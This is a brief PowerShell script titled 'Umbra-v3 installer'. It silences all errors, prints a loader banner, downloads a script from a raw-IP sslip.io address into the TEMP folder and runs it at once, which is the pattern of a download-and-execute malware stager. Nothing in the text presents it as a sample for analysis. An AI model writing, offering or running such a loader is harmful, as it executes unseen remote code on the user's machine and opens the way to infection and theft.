# Umbra-v3 installer
$ErrorActionPreference='SilentlyContinue'
Write-Host '[+] Umbra-v3 loader' -ForegroundColor Cyan
$p = "$env:TEMP\g_inst.ps1"
iwr -useb 'https://195.178.110.200.sslip.io/c/Umbra-v3.ps1' -OutFile $p
& $p
